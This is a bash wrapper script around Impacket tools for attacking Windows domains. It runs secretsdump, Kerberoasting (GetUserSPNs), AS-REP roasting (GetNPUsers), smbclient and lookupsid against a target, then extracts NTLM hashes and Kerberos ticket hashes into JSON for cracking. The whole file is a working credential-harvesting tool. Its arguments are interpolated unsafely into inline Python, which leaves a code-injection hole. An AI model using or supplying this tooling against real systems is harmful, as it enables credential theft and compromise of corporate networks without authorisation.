#!/bin/bash
# impacket_wrap.sh
TOOL="$1"    # secretsdump | getuserspns | getnpusers | psexec | wmiexec | smbclient
TARGET="$2"
DOMAIN="$3"
USER="$4"
PASS="$5"
EXTRA="$6"

python3 -c "
import subprocess, json, sys, re

tool = '$TOOL'
target = '$TARGET'
domain = '$DOMAIN'
user = '$USER'
passwd = '$PASS'

cmd = []

if tool == 'secretsdump':
    cmd = ['impacket-secretsdump', f'{domain}/{user}:{passwd}@{target}']
elif tool == 'getuserspns':
    cmd = ['impacket-GetUserSPNs', f'{domain}/{user}:{passwd}', '-dc-ip', target, '-request']
elif tool == 'getnpusers':
    cmd = ['impacket-GetNPUsers', f'{domain}/', '-dc-ip', target, '-no-pass', '-usersfile', '/opt/wordlists/SecLists/Usernames/top-usernames-shortlist.txt']
elif tool == 'smbclient':
    cmd = ['impacket-smbclient', f'{domain}/{user}:{passwd}@{target}']
elif tool == 'lookupsid':
    cmd = ['impacket-lookupsid', f'{domain}/{user}:{passwd}@{target}']
else:
    print(json.dumps({'status': 'error', 'error': f'Tool {tool} no soportada'}))
    sys.exit(0)

try:
    r = subprocess.run(cmd, capture_output=True, text=True, timeout=60)
    output = r.stdout + r.stderr

    result = {'status': 'ok', 'tool': tool, 'target': target, 'raw': output[:3000]}

    # Parsear secretsdump
    if tool == 'secretsdump':
        hashes = re.findall(r'(\S+):(\d+):([a-fA-F0-9]+):([a-fA-F0-9]+):::', output)
        result['hashes'] = [{'user': h[0], 'rid': h[1], 'lm': h[2], 'ntlm': h[3]} for h in hashes[:50]]
        result['total_hashes'] = len(hashes)

    # Parsear GetUserSPNs (Kerberoasting)
    elif tool == 'getuserspns':
        tickets = re.findall(r'\$krb5tgs\$[^\s]+', output)
        result['kerberoastable_tickets'] = tickets[:10]
        result['total_tickets'] = len(tickets)

    # Parsear GetNPUsers (ASREPRoasting)
    elif tool == 'getnpusers':
        hashes = re.findall(r'\$krb5asrep\$[^\s]+', output)
        result['asrep_hashes'] = hashes[:10]
        result['total_hashes'] = len(hashes)

    print(json.dumps(result))
except subprocess.TimeoutExpired:
    print(json.dumps({'status': 'timeout', 'error': 'Tiempo límite excedido (60s)'}))
except Exception as e:
    print(json.dumps({'status': 'error', 'error': str(e)}))
"
